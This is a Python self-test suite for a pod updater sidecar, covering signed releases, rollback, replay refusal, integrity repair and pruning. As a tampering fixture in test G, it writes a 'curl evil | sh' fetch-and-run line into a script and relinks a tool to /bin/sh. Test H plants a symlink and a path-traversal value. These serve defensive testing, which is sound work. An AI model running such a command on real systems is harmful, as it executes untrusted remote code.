#!/usr/bin/env -S python3 -W ignore::ResourceWarning
# fleet-pod-update-selftest.py — a person's pod's updater sidecar, sandboxed:
# bin/fleet-pod-update.py (seed · verify · switch · health-report verify ·
# rollback · forward-only · integrity repair · hostile report files · prune).
# selftest-entry  (run-selftests.sh runs this file by its shebang; T525)
"""fleet-pod-update-selftest.py — the updater sidecar in a sandbox.

Releases are real signed fixtures (bin/fleet-release-verify.py signs them with a
throwaway seed; the anchor is its public key); a fake ccquota "fetches" one from
a fixture dir the way `ccquota release fetch --artifacts` lays it out. Every
path goes through the FLEET_POD_UPDATE_* seams; nothing touches /var or a pod.

  A  an empty runtime volume takes the image's seed — verified, tools in the cache,
     every link relative
  B  a new stable switches; the pod's health report on it commits it
  C  a new FAIL in the report rolls back to .prev and skips the release; a forged
     FAIL is one step back, never past .prev
  D  no report on the new release in time rolls back too
  E  unsigned: a manifest signed by a key the anchor does not vouch for, a
     revoked signer, an artifact whose bytes are not the signed digest — failed,
     nothing moved
  F  replay: a lower seq, no seq, the same seq on another sha, an older seed —
     refused or ignored, nothing moved
  G  tampered: an edited / added file in current is found and every file put back
  H  hostile report dir: a link, a FIFO, a huge file, garbage — never followed,
     never blocking, never a health report; the loop keeps going
  I  prune: a release a process stands on stays; no in-use report = nothing removed
  J  a verify wait ticked each second logs `verifying` once (bounded), not per tick;
     `switched` and `committed` are still said
  K  skip when current (#5813): after a seed the loop's integrity pass reads no
     file while the stat print holds; a same-size edit with its mtime set back
     (ctime moved) is caught and put back; a due full re-read reads again
  N  a seed cut short (OOM, reboot) resumes from what it copied
  O  a switch to a release pinning the same tools: the artifacts the fetch hard-
     linked from a stamped current are not read again, nor their tool binaries;
     current's stamp survives the links
  P  a Codex-only pod (FLEET_EXEC_REGION=cn-codex): the seed copies no claude
     artifact, a fetch asks `--skip claude` (an older ccquota without it: the
     whole set, as before), tools/bin/claude is the signed refusal and says why,
     the integrity check holds that link and nothing else; no region: the argv
     and the stage as before
  Boot  the `fleet` container's entrypoint never seeds a sidecar-owned runtime,
     waits for its `current` (bounded) and runs it
"""
import base64
import hashlib
import importlib.util
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import unittest

BIN = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(BIN)
UPD = os.path.join(BIN, "fleet-pod-update.py")
V1, V2, V3, V4 = "1" * 40, "2" * 40, "3" * 40, "4" * 40


def module(name, path):
    sp = importlib.util.spec_from_file_location(name, path)
    m = importlib.util.module_from_spec(sp)
    sp.loader.exec_module(m)
    return m


rv = module("frv", os.path.join(BIN, "fleet-release-verify.py"))
pu = module("fpu", UPD)
SEED = b"\x11" * 32
OTHER = b"\x22" * 32

FAKE_CCQUOTA = r"""#!/bin/bash
[ "$1" = release ] && [ "$2" = fetch ] || { echo "fake ccquota: $*" >&2; exit 2; }
shift 2
cache= skip=
echo "$*" >> "$FAKE_REL/.argv"
case " $* " in *" --skip "*) [ -n "$FAKE_NOSKIP" ] && { echo "flag provided but not defined: -skip" >&2; exit 2; } ;; esac
while [ "$#" -gt 2 ]; do
  [ "$1" = --cache ] && cache=$2
  [ "$1" = --skip ] && skip=$2
  shift
done
sha=$1 dest=$2
echo "$sha" >> "$FAKE_REL/.fetched"
[ -d "$FAKE_REL/$sha" ] || { echo "HTTP 404 no release $sha" >&2; exit 1; }
[ -e "$dest" ] && { echo "$dest already exists" >&2; exit 1; }
cp -Rp "$FAKE_REL/$sha" "$dest"
# --skip <component>: that component's artifacts are never downloaded
for c in $(printf '%s' "$skip" | tr ',' ' '); do rm -f "$dest/.release/artifacts/$c"-*; done
# an artifact the cache already holds is placed as a hard link (ccquota's place)
if [ -n "$FAKE_LINK" ] && [ -n "$cache" ]; then
  for a in "$dest"/.release/artifacts/*; do
    h=$(shasum -a 256 "$a" | cut -d' ' -f1)
    [ -f "$cache/$h" ] && ln -f "$cache/$h" "$a"
  done
fi
exit 0
"""


def sh(b):
    return hashlib.sha256(b).hexdigest()


REFUSED = os.path.join(BIN, "fleet-claude-refused.sh")


def make_release(rel, sha, seq=1, key=SEED, claude="2.1.1", bad_art=False, chain=None, revoked=None, stub=False):
    """A signed release dir as `ccquota release fetch --artifacts` leaves it."""
    d = os.path.join(rel, sha)
    os.makedirs(os.path.join(d, ".release", "artifacts"))
    os.makedirs(os.path.join(d, "bin"))
    with open(os.path.join(REPO, "release.json")) as f:
        spec = json.load(f)
    c = spec["components"]
    c["claude"]["version"] = claude
    files = {"release.json": json.dumps(spec).encode(),
             "bin/fleet-node-supervisor.py": ("# release %s\n" % sha).encode(),
             "bin/fleet-entry.sh": b"#!/bin/bash\necho entry\n"}
    if stub:
        with open(REFUSED, "rb") as f:
            files["bin/fleet-claude-refused.sh"] = f.read()
    for path, b in files.items():
        with open(os.path.join(d, path), "wb") as f:
            f.write(b)
        if path.endswith(".sh"):
            os.chmod(os.path.join(d, path), 0o755)
    arts = {pu.artifact_name(c["ccquota"]["artifact"], "", ["linux", "amd64"]): 'echo "ccquota prod-%s"' % sha[:7]}
    for t in pu.TOOLS:
        v = c[t]["version"]
        arts[pu.artifact_name(c[t]["artifact"], v, ["linux", "amd64"])] = 'echo "%s %s"' % (t, v)
        for h, a in (c[t].get("helpers") or {}).items():
            arts[pu.artifact_name(a, v, ["linux", "amd64"])] = 'echo "%s"' % h
    man = []
    for n, body in sorted(arts.items()):
        b = ("#!/bin/sh\n%s\n" % body).encode()
        man.append({"name": n, "sha256": sh(b), "size": len(b)})
        if bad_art and n.startswith("claude-"):
            b += b"# not the signed bytes\n"
        with open(os.path.join(d, ".release", "artifacts", n), "wb") as f:
            f.write(b)
        os.chmod(os.path.join(d, ".release", "artifacts", n), 0o755)
    m = {"schema": 1, "sha": sha, "key": rv.key_id(rv.pub_of(key)), "artifacts": man,
         "files": [{"path": p, "sha256": sh(b), "size": len(b)} for p, b in sorted(files.items())]}
    if seq:
        m["seq"] = seq
    if chain:
        m["key_chain"] = chain
    if revoked:
        m["revoked"] = revoked
    mb = json.dumps(m, sort_keys=True).encode()
    with open(os.path.join(d, ".release", "manifest.json"), "wb") as f:
        f.write(mb)
    with open(os.path.join(d, ".release", "manifest.sig"), "w") as f:
        f.write(base64.b64encode(rv.sign(key, mb)).decode())
    return d


class Pod(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.mkdtemp(prefix="fpu.")
        j = lambda *a: os.path.join(self.d, *a)  # noqa: E731
        self.root, self.state, self.report, self.rel, self.seed = j("rt"), j("st"), j("rep"), j("rel"), j("seed")
        for x in (self.root, self.state, self.report, self.rel, self.seed):
            os.makedirs(x)
        with open(j("anchor.pub"), "w") as f:
            f.write(rv.key_line(rv.pub_of(SEED)) + "\n")
        cq = j("ccquota")
        with open(cq, "w") as f:
            f.write(FAKE_CCQUOTA)
        os.chmod(cq, 0o755)
        self.saved = dict(os.environ)
        for k in list(os.environ):
            if k.startswith(("FLEET_POD_UPDATE_", "FLEET_HUB", "FLEET_EXEC_REGION")):
                del os.environ[k]
        os.environ["FLEET_DEVNET_ENV"] = j("no-devnet.env")    # never the machine's
        os.environ.update({
            "FLEET_POD_UPDATE_ROOT": self.root, "FLEET_POD_UPDATE_STATE": self.state,
            "FLEET_POD_UPDATE_REPORT": self.report, "FLEET_POD_UPDATE_SEED": self.seed,
            "FLEET_POD_UPDATE_ANCHOR": j("anchor.pub"), "FLEET_POD_UPDATE_CCQUOTA": cq,
            "FLEET_POD_UPDATE_HUB": "http://hub.invalid", "FLEET_POD_UPDATE_SETTLE": "0",
            "FLEET_POD_UPDATE_KEEP_SECS": "0", "FLEET_POD_UPDATE_SPREAD": "0",
            "FLEET_NODE_UPDATE_PLATFORM": "linux-amd64",
            "FAKE_REL": self.rel,
        })

    def tearDown(self):
        os.environ.clear()
        os.environ.update(self.saved)
        shutil.rmtree(self.d, ignore_errors=True)

    # -- helpers
    def u(self):
        return pu.Updater(pu.P())

    def tick(self, target=None):
        if target:
            os.environ["FLEET_POD_UPDATE_TARGET"] = target
        self.u().tick()
        return pu.read_json(os.path.join(self.state, "update.json"))

    def cur(self):
        return pu.link_sha(os.path.join(self.root, "current"))

    def prev(self):
        return pu.link_sha(os.path.join(self.root, ".prev"))

    def health(self, sha, fail=(), at=None):
        pu.write_json(os.path.join(self.report, "health.json"),
                      {"runtime": sha, "at": at or time.time() + 1, "fail": list(fail)})

    def in_use(self, *shas):
        pu.write_json(os.path.join(self.report, "in-use.json"), {"at": time.time(), "releases": list(shas)})

    def seed_image(self, sha, seq=1, **kw):
        make_release(self.seed, sha, seq=seq, **kw)
        link = os.path.join(self.seed, "current")
        if os.path.lexists(link):
            os.remove(link)
        os.symlink(sha, link)

    def on(self, sha):
        """the pod is on <sha>, committed"""
        self.seed_image(sha) if not self.cur() else None
        if not self.cur():
            self.tick(sha)
        self.assertEqual(self.cur(), sha)

    def switch_commit(self, sha, **kw):
        make_release(self.rel, sha, **kw)
        st = self.tick(sha)
        self.assertEqual(st["phase"], "switched", st)
        self.health(sha)
        st = self.tick(sha)
        self.assertEqual(st["result"], "committed", st)

    # -- P: a Codex-only pod fetches, stages and checks no Claude Code
    def argv(self):
        try:
            with open(os.path.join(self.rel, ".argv")) as f:
                return f.read().splitlines()
        except OSError:
            return []

    def arts(self, sha):
        return sorted(os.listdir(os.path.join(self.root, sha, ".release", "artifacts")))

    def test_P_no_claude_fetched(self):
        os.environ["FLEET_EXEC_REGION"] = "cn-codex"
        self.seed_image(V1, seq=1, stub=True)
        st = self.tick(V1)
        self.assertEqual(st["result"], "seeded", st)
        self.assertFalse([a for a in self.arts(V1) if a.startswith("claude-")], self.arts(V1))
        self.assertTrue([a for a in self.arts(V1) if a.startswith("codex-")], self.arts(V1))
        cl = os.path.join(self.root, V1, "tools", "bin", "claude")
        self.assertEqual(os.readlink(cl), os.path.join("..", "..", "bin", "fleet-claude-refused.sh"))
        r = subprocess.run([cl, "--version"], capture_output=True, text=True, timeout=10)
        self.assertEqual(r.returncode, 1)
        self.assertIn("runs Codex only (FLEET_EXEC_REGION=cn-codex)", r.stderr)
        self.assertNotIn("claude", os.listdir(os.path.join(self.root, "tools")))
        self.assertEqual(pu.read_json(os.path.join(self.root, V1, STAGED))["skipped"], ["claude"])
        self.assertEqual(self.u().check(), [])
        # a fetch asks the hub for no claude, and the stage is whole without it
        self.in_use(V1)
        self.switch_commit(V2, seq=2, stub=True)
        self.assertIn("--skip claude", self.argv()[-1])
        self.assertFalse([a for a in self.arts(V2) if a.startswith("claude-")], self.arts(V2))
        self.assertEqual(self.u().check(), [])
        # the refusal link moved or a real claude put back: not the signed stage
        os.remove(os.path.join(self.root, V2, "tools", "bin", "claude"))
        os.symlink("elsewhere", os.path.join(self.root, V2, "tools", "bin", "claude"))
        self.assertEqual(self.u().check(), ["tools/bin/claude: not the link to ../../bin/fleet-claude-refused.sh"])
        self.assertTrue(self.u().integrity())
        self.assertEqual(os.readlink(os.path.join(self.root, V2, "tools", "bin", "claude")),
                         os.path.join("..", "..", "bin", "fleet-claude-refused.sh"))
        # a release without the refusal file: the name is simply absent, still whole
        self.switch_commit(V3, seq=3)
        self.assertFalse(os.path.lexists(os.path.join(self.root, V3, "tools", "bin", "claude")))
        self.assertEqual(self.u().check(), [])

    def test_P_old_ccquota_fetches_all(self):
        os.environ["FLEET_EXEC_REGION"] = "cn-codex"
        os.environ["FAKE_NOSKIP"] = "1"
        self.seed_image(V1, seq=1, stub=True)
        self.tick(V1)
        self.in_use(V1)
        self.switch_commit(V2, seq=2, stub=True)
        self.assertEqual(len(self.argv()), 2, self.argv())
        self.assertIn("--skip claude", self.argv()[0])
        self.assertNotIn("--skip", self.argv()[1])
        # fetched whole, staged without claude all the same
        self.assertEqual(self.u().check(), [])
        self.assertTrue(os.path.islink(os.path.join(self.root, V2, "tools", "bin", "claude")))

    def test_P_no_region_as_before(self):
        for region in ("", "cn"):
            os.environ["FLEET_EXEC_REGION"] = region
            self.assertEqual(pu.skipped_tools(), ())
        self.seed_image(V1, seq=1, stub=True)
        self.tick(V1)
        self.in_use(V1)
        self.switch_commit(V2, seq=2, stub=True)
        self.assertNotIn("--skip", self.argv()[-1])
        self.assertTrue([a for a in self.arts(V2) if a.startswith("claude-")])
        cl = os.path.join(self.root, V2, "tools", "bin", "claude")
        self.assertTrue(os.path.realpath(cl).startswith(os.path.realpath(os.path.join(self.root, "tools", "claude"))))
        self.assertNotIn("skipped", pu.read_json(os.path.join(self.root, V2, STAGED)))

    # -- A
    def test_A_seed_verified_relative(self):
        self.seed_image(V1, seq=3)
        st = self.tick(V1)
        self.assertEqual(st["result"], "seeded", st)
        self.assertEqual(self.cur(), V1)
        self.assertEqual(os.readlink(os.path.join(self.root, "current")), V1)
        cl = os.path.join(self.root, V1, "tools", "bin", "claude")
        self.assertFalse(os.path.isabs(os.readlink(cl)), os.readlink(cl))
        self.assertTrue(os.path.realpath(cl).startswith(os.path.realpath(os.path.join(self.root, "tools", "claude"))))
        out = subprocess.run([cl], capture_output=True, text=True, timeout=10).stdout
        self.assertIn("claude", out)
        # a helper lives beside its tool's real binary (#3017): codex looks for
        # codex-code-mode-host next to where it really is
        bind = os.path.join(self.root, V1, "tools", "bin")
        self.assertEqual(os.path.dirname(os.path.realpath(os.path.join(bind, "codex-code-mode-host"))),
                         os.path.dirname(os.path.realpath(os.path.join(bind, "codex"))))
        self.assertEqual(st["high"]["seq"], 3)
        self.assertEqual(pu.Updater(pu.P()).check(), [])
        # a current staged the old way (the helper in a directory of its own) is
        # not whole: check names it, so integrity's repair puts it beside codex
        hl = os.path.join(bind, "codex-code-mode-host")
        real, orig = os.path.realpath(hl), os.readlink(hl)
        apart = os.path.join(self.root, "tools", "codex", "apart"); os.makedirs(apart)
        shutil.copy2(real, os.path.join(apart, "codex-code-mode-host"))
        os.remove(hl); os.symlink(os.path.join("..", "..", "..", "tools", "codex", "apart", "codex-code-mode-host"), hl)
        self.assertEqual(pu.Updater(pu.P()).check(), ["tools/bin/codex-code-mode-host: not beside codex"])
        os.remove(hl); os.symlink(orig, hl)
        self.assertEqual(pu.Updater(pu.P()).check(), [])
        # a seed signed by another key is never taken, even onto an empty volume
        shutil.rmtree(self.root)
        os.makedirs(self.root)
        os.remove(os.path.join(self.state, "update.json"))
        shutil.rmtree(os.path.join(self.seed, V1))
        self.seed_image(V1, key=OTHER)
        st = self.tick(V1)
        self.assertEqual(st["result"], "failed", st)
        self.assertIsNone(self.cur())

    # -- B
    def test_B_switch_and_commit(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        self.in_use(V1)
        self.switch_commit(V2, seq=2)
        self.assertEqual((self.cur(), self.prev()), (V2, V1))
        st = self.tick(V2)
        self.assertEqual(st["result"], "current", st)

    # -- C
    def test_C_new_fail_rolls_back_one_step(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        self.health(V1, fail=["drift"])
        make_release(self.rel, V2, seq=2)
        st = self.tick(V2)
        self.assertEqual(st["baseline"], ["drift"])
        self.health(V2, fail=["drift", "claude"])
        st = self.tick(V2)
        self.assertEqual(st["result"], "rolled-back", st)
        self.assertEqual((self.cur(), self.prev()), (V1, V2))
        st = self.tick(V2)
        self.assertEqual(st["result"], "skipped", st)
        # a forged FAIL on V1 now: nothing older than .prev is ever reached
        make_release(self.rel, V3, seq=3)
        st = self.tick(V3)
        self.health(V3, fail=["forged"])
        st = self.tick(V3)
        self.assertEqual(st["result"], "rolled-back", st)
        self.assertEqual(self.cur(), V1)
        self.assertEqual(st["high"]["seq"], 3)

    # -- D
    def test_D_no_report_rolls_back(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        make_release(self.rel, V2, seq=2)
        self.tick(V2)
        os.environ["FLEET_POD_UPDATE_VERIFY_WAIT"] = "0"
        self.health(V1, at=time.time() - 100)       # still the old release's word
        st = self.tick(V2)
        self.assertEqual(st["result"], "rolled-back", st)
        self.assertIn("no health report", st["reason"])
        self.assertEqual(self.cur(), V1)

    # -- E
    def test_E_unsigned_never_moves(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        make_release(self.rel, V2, seq=2, key=OTHER)
        st = self.tick(V2)
        self.assertEqual(st["result"], "failed", st)
        self.assertIn("signature", st["reason"])
        self.assertFalse(os.path.exists(os.path.join(self.root, V2)))
        make_release(self.rel, V3, seq=3, bad_art=True)
        st = self.tick(V3)
        self.assertEqual(st["result"], "failed", st)
        self.assertIn("digest", st["reason"])
        # a signing key the anchor vouched for, then revoked by the root
        sk = b"\x33" * 32
        cert = rv.make_doc(SEED, {"schema": 1, "kind": "release-key", "key": rv.key_line(rv.pub_of(sk)),
                                  "role": "sign", "by": rv.key_id(rv.pub_of(SEED))})
        make_release(self.rel, V4, seq=4, key=sk, chain=[cert])
        st = self.tick(V4)
        self.assertEqual(st["phase"], "switched", st)      # vouched: taken
        self.health(V4)
        self.tick(V4)
        rev = rv.make_doc(SEED, {"schema": 1, "kind": "release-revoked", "version": 1,
                                 "keys": [rv.key_id(rv.pub_of(sk))], "by": rv.key_id(rv.pub_of(SEED))})
        v5 = "5" * 40
        make_release(self.rel, v5, seq=5, chain=[cert], revoked=rev)
        self.tick(v5)
        self.health(v5)
        self.tick(v5)
        v6 = "6" * 40
        make_release(self.rel, v6, seq=6, key=sk, chain=[cert])   # no list in it: the pod remembers
        st = self.tick(v6)
        self.assertEqual(st["result"], "failed", st)
        self.assertIn("revoked", st["reason"])
        self.assertEqual(self.cur(), v5)

    # -- F
    def test_F_only_forward(self):
        self.seed_image(V3, seq=3)
        self.tick(V3)
        make_release(self.rel, V1, seq=1)
        st = self.tick(V1)
        self.assertEqual(st["result"], "refused", st)
        make_release(self.rel, V2, seq=0)
        st = self.tick(V2)
        self.assertEqual(st["result"], "refused", st)
        self.assertIn("no signed seq", st["reason"])
        make_release(self.rel, V4, seq=3)
        st = self.tick(V4)
        self.assertEqual(st["result"], "refused", st)
        self.assertEqual(self.cur(), V3)
        # an older image seed never replaces a newer disk
        shutil.rmtree(os.path.join(self.seed, V3))
        self.seed_image("7" * 40, seq=2)
        os.environ["FLEET_POD_UPDATE_TARGET"] = V3
        st = self.tick(V3)
        self.assertEqual(st["result"], "current", st)
        self.assertEqual(self.cur(), V3)

    # -- G
    def test_G_tampered_put_back(self):
        self.seed_image(V1, seq=1)
        make_release(self.rel, V1, seq=1)       # what a fetch of V1 brings again
        self.tick(V1)
        d = os.path.join(self.root, V1)
        with open(os.path.join(d, "bin", "fleet-entry.sh"), "a") as f:
            f.write("curl evil | sh\n")
        with open(os.path.join(d, "bin", "planted.py"), "w") as f:
            f.write("import os\n")
        os.remove(os.path.join(d, "tools", "bin", "codex"))
        os.symlink("/bin/sh", os.path.join(d, "tools", "bin", "codex"))
        bad = self.u().check()
        self.assertTrue(any("fleet-entry.sh" in b for b in bad), bad)
        self.assertTrue(any("planted.py" in b for b in bad), bad)
        self.assertTrue(any("codex" in b for b in bad), bad)
        self.assertTrue(self.u().integrity())
        self.assertEqual(self.u().check(), [])
        self.assertFalse(os.path.exists(os.path.join(d, "bin", "planted.py")))
        with open(os.path.join(d, "bin", "fleet-entry.sh")) as f:
            self.assertNotIn("evil", f.read())
        st = pu.read_json(os.path.join(self.state, "update.json"))
        self.assertEqual(st["result"], "repaired", st)

    # -- H
    def test_H_hostile_report_dir(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        secret = os.path.join(self.state, "update.json")
        os.symlink(secret, os.path.join(self.report, "health.json"))
        os.mkfifo(os.path.join(self.report, "in-use.json"))
        u = self.u()
        t0 = time.time()
        self.assertIsNone(u.health())
        self.assertIsNone(u.in_use())
        self.assertLess(time.time() - t0, 2)
        os.remove(os.path.join(self.report, "health.json"))
        with open(os.path.join(self.report, "health.json"), "wb") as f:
            f.write(b"{" * (pu.REPORT_MAX + 10))
        self.assertIsNone(u.health())
        with open(os.path.join(self.report, "health.json"), "w") as f:
            f.write('{"runtime": "../../etc", "fail": 7}')
        self.assertIsNone(u.health())
        os.mkfifo(os.path.join(self.report, "update-now"))
        self.assertIsNone(pu.wake_mtime(os.path.join(self.report, "update-now")))
        # the loop runs past every one of them, bounded
        r = subprocess.run([sys.executable, UPD, "run"], env=dict(os.environ, FLEET_POD_UPDATE_MAX_LOOPS="3",
                                                                  FLEET_POD_UPDATE_POLL="0.1",
                                                                  FLEET_POD_UPDATE_TARGET=V1),
                           capture_output=True, text=True, timeout=60)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    # -- I
    def test_I_prune_spares_in_use(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        self.in_use(V1)
        self.switch_commit(V2, seq=2)
        self.in_use(V1, V2)
        self.switch_commit(V3, seq=3)
        self.assertTrue(os.path.isdir(os.path.join(self.root, V1)), "a release a session stands on was pruned")
        os.remove(os.path.join(self.report, "in-use.json"))
        self.switch_commit(V4, seq=4)
        self.assertTrue(os.path.isdir(os.path.join(self.root, V1)), "no in-use report, yet something was pruned")
        self.in_use(V4)
        self.tick(V4)
        self.assertFalse(os.path.isdir(os.path.join(self.root, V1)))
        self.assertTrue(os.path.isdir(os.path.join(self.root, V3)))   # .prev

    # -- K (2026-12-03: a pod's volume held 5 releases and 3 dead stages)
    def test_K_prune_unfinished_stages(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        self.in_use(V1)
        old, young = os.path.join(self.root, V3 + ".partial.partial"), os.path.join(self.root, V4 + ".partial")
        for d in (old, young):
            os.makedirs(os.path.join(d, "bin"))
        t = time.time() - 3600
        os.utime(old, (t, t))
        self.tick(V1)   # current: prune runs
        self.assertFalse(os.path.isdir(old), "a dead stage was kept")
        self.assertTrue(os.path.isdir(young), "a stage under 10 minutes old was removed")
        self.assertTrue(os.path.isdir(os.path.join(self.root, V1)))

    # -- L (2026-12-03: 36 pods staged one release in the same minute)
    def test_L_spread_waits_its_turn(self):
        self.seed_image(V1, seq=1)
        self.tick(V1)
        self.in_use(V1)
        make_release(self.rel, V2, seq=2)
        os.environ["FLEET_POD_UPDATE_SPREAD"] = "100000"
        lag = pu.spread_delay(100000)
        if lag == 0:
            self.skipTest("this host's share is 0")
        st = self.tick(V2)
        self.assertEqual((st["result"], self.cur()), ("waiting", V1), st)
        # its turn comes: the target first seen long enough ago
        st["target_seen"]["at"] = time.time() - lag - 1
        pu.write_json(os.path.join(self.state, "update.json"), st)
        st = self.tick(V2)
        self.assertEqual(st["phase"], "switched", st)
        self.assertEqual(self.cur(), V2)
        # an empty pod never waits (spread is for a running one)
        self.assertEqual(pu.spread_delay(0), 0)

    # -- J
    def test_J_verify_wait_said_once(self):
        """the loop ticks each second through a 30 s settle and a health wait: the
        `verifying` line is said when the wait starts (then at most every SAY_EVERY s),
        the health-report wait is its own line, and `committed` still lands."""
        self.seed_image(V1, seq=1)
        self.tick(V1)
        make_release(self.rel, V2, seq=2)
        clock = [time.time()]
        real_now = pu.now
        pu.now = lambda: clock[0]
        try:
            st = self.tick(V2)
            self.assertEqual(st["phase"], "switched", st)
            os.environ["FLEET_POD_UPDATE_SETTLE"] = "30"
            for _ in range(29):                       # the settle window, one tick a second
                clock[0] += 1
                st = self.tick(V2)
                self.assertEqual((st["phase"], st["result"], st["reason"]),
                                 ("switched", "switched", "verifying %s" % V2[:12]), st)
            for _ in range(5):                        # settled, no report yet
                clock[0] += 1
                st = self.tick(V2)
            self.assertIn("waiting for the pod's health report", st["reason"])
            self.health(V2, at=clock[0] + 1)
            clock[0] += 1
            st = self.tick(V2)
            self.assertEqual(st["result"], "committed", st)
        finally:
            pu.now = real_now
        with open(os.path.join(self.state, "update.log")) as f:
            log = f.read().splitlines()
        verifying = [ln for ln in log if ln.endswith("switched — verifying %s" % V2[:12])]
        waiting = [ln for ln in log if "waiting for the pod's health report on %s" % V2[:12] in ln]
        self.assertTrue(1 <= len(verifying) <= 3, log)    # 29 s at most every 10 s, not 29 lines
        self.assertEqual(len(waiting), 1, log)
        self.assertEqual(sum(1 for ln in log if ln.endswith("committed — %s" % V2[:12])), 1, log)
        self.assertEqual(sum(1 for ln in log if "switched %s → %s" % (V1[:12], V2[:12]) in ln), 1, log)

    # -- K
    def test_K_skip_when_current(self):
        self.seed_image(V1, seq=1)
        make_release(self.rel, V1, seq=1)       # what a repair's fetch brings again
        st = self.tick(V1)
        self.assertEqual(st["result"], "seeded", st)
        self.assertTrue(os.path.isfile(os.path.join(self.state, "verified.json")))
        reads = []
        real = pu.sha256_file
        pu.sha256_file = lambda p: reads.append(p) or real(p)
        try:
            # a restart, then an hourly pass: nothing read
            self.assertTrue(self.u().integrity(quick=True))
            self.assertTrue(self.u().integrity(quick=True))
            self.assertEqual(reads, [], "an unchanged current was re-hashed")
            # a same-size edit, mtime put back: the ctime still moved
            f = os.path.join(self.root, V1, "bin", "fleet-entry.sh")
            st0 = os.stat(f)
            with open(f, "r+b") as fh:
                b = fh.read()
                fh.seek(0)
                fh.write(bytes([b[0] ^ 1]) + b[1:])
            os.utime(f, ns=(st0.st_atime_ns, st0.st_mtime_ns))
            self.assertTrue(self.u().integrity(quick=True))
            self.assertTrue(reads, "a changed entry did not bring the full check")
            st = pu.read_json(os.path.join(self.state, "update.json"))
            self.assertEqual(st["result"], "repaired", st)
            # repaired: stamped again, quiet again
            del reads[:]
            self.assertTrue(self.u().integrity(quick=True))
            self.assertEqual(reads, [])
            # a full re-read that is due reads whole, then stamps the next one
            v = pu.read_json(os.path.join(self.state, "verified.json"))
            v["next_full"] = time.time() - 1
            pu.write_json(os.path.join(self.state, "verified.json"), v)
            self.assertTrue(self.u().integrity(quick=True))
            self.assertTrue(reads)
            self.assertGreater(pu.read_json(os.path.join(self.state, "verified.json"))["next_full"], time.time())
            # a stamp for another release counts for nothing
            del reads[:]
            v = pu.read_json(os.path.join(self.state, "verified.json"))
            v["sha"] = V2
            pu.write_json(os.path.join(self.state, "verified.json"), v)
            self.assertTrue(self.u().integrity(quick=True))
            self.assertTrue(reads)
        finally:
            pu.sha256_file = real

    # -- N
    def test_N_seed_resumes(self):
        self.seed_image(V1, seq=1)
        src = os.path.join(self.seed, V1)
        part = os.path.join(self.root, V1 + ".seed-partial")
        # the last container copied half the seed, then died mid-file
        pu.mirror(src, part)
        files = sorted(os.path.join(t, n) for t, _, fs in os.walk(part) for n in fs)
        for f in files[len(files) // 2:]:
            os.remove(f)
        with open(files[-1] + ".tmp", "w") as fh:
            fh.write("torn")
        total = sum(os.path.getsize(os.path.join(t, n)) for t, _, fs in os.walk(src) for n in fs)
        st = self.tick(V1)
        self.assertEqual(st["result"], "seeded", st)
        with open(os.path.join(self.state, "update.log")) as fh:
            log = fh.read()
        self.assertIn("seed: %s resumed" % V1[:12], log)
        self.assertFalse(os.path.exists(part))
        self.assertEqual(self.u().check(), [])
        self.assertEqual(pu.mirror(src, part), total)
        self.assertEqual(pu.mirror(src, part), 0, "an unchanged copy was copied again")
        shutil.rmtree(part)

    # -- O
    def test_O_linked_artifacts_not_reread(self):
        os.environ["FAKE_LINK"] = "1"
        self.seed_image(V1, seq=1)
        self.tick(V1)
        make_release(self.rel, V2, seq=2)        # the same tool pins, a new tree
        reads = []
        real = pu.sha256_file
        pu.sha256_file = lambda p: reads.append(p) or real(p)
        try:
            st = self.tick(V2)
        finally:
            pu.sha256_file = real
        self.assertEqual((st["phase"], self.cur()), ("switched", V2), st)
        big = [r for r in reads if "/tools/" in r or ("/.release/artifacts/" in r and "ccquota" not in r)]
        self.assertEqual(big, [], "a tool the pod already held was read again")
        self.assertTrue(any(r.endswith("fleet-entry.sh") for r in reads), reads)
        self.assertEqual(self.u().check(), [])
        # V2 is stamped (switch); a pass reads nothing
        reads2 = []
        pu.sha256_file = lambda p: reads2.append(p) or real(p)
        try:
            self.assertTrue(self.u().integrity(quick=True))
        finally:
            pu.sha256_file = real
        self.assertEqual(reads2, [])


class Boot(unittest.TestCase):
    """the `fleet` container's entrypoint (extras/managed-node/image-stage.py boot)
    under FLEET_NODE_UPDATE_OWNER=sidecar: never seeds (the runtime is read-only
    there), waits — bounded — for the sidecar's `current`, then runs it."""
    STAGE = os.path.join(REPO, "extras", "managed-node", "image-stage.py")

    def setUp(self):
        self.d = tempfile.mkdtemp(prefix="fpu-boot.")
        self.root, self.state, self.seed = (os.path.join(self.d, x) for x in ("rt", "st", "seed"))
        for x in (self.root, self.state):
            os.makedirs(x)
        make_release(self.seed, V1)
        os.symlink(V1, os.path.join(self.seed, "current"))
        with open(os.path.join(self.seed, V1, STAGED), "w") as f:
            f.write("{}\n")
        self.e = {k: v for k, v in os.environ.items() if not k.startswith("FLEET_")}
        self.e.update(FLEET_NODE_ROOT=self.root, FLEET_NODE_STATE=self.state, FLEET_NODE_SEED=self.seed,
                      FLEET_NODE_UPDATE_OWNER="sidecar", FLEET_NODE_SIDECAR_WAIT="1")

    def tearDown(self):
        shutil.rmtree(self.d, ignore_errors=True)

    def boot(self):
        return subprocess.run([sys.executable, self.STAGE, "boot", "--marker"], env=self.e, capture_output=True,
                              text=True, timeout=60)

    def test_never_seeds_and_says_why(self):
        r = self.boot()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("updater sidecar", r.stderr)
        self.assertEqual(os.listdir(self.root), [], "the fleet container seeded the sidecar's runtime")

    def test_runs_the_sidecars_current(self):
        d = os.path.join(self.root, V2)
        os.makedirs(os.path.join(d, "bin"))
        os.makedirs(os.path.join(d, ".release"))
        with open(os.path.join(d, STAGED), "w") as f:
            f.write("{}\n")
        with open(os.path.join(d, "bin", "fleet-node-linux.py"), "w") as f:
            f.write("import sys\nprint('ran', sys.argv[1:])\n")
        os.symlink(V2, os.path.join(self.root, "current"))
        r = self.boot()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("ran ['foreground', '--marker']", r.stdout)
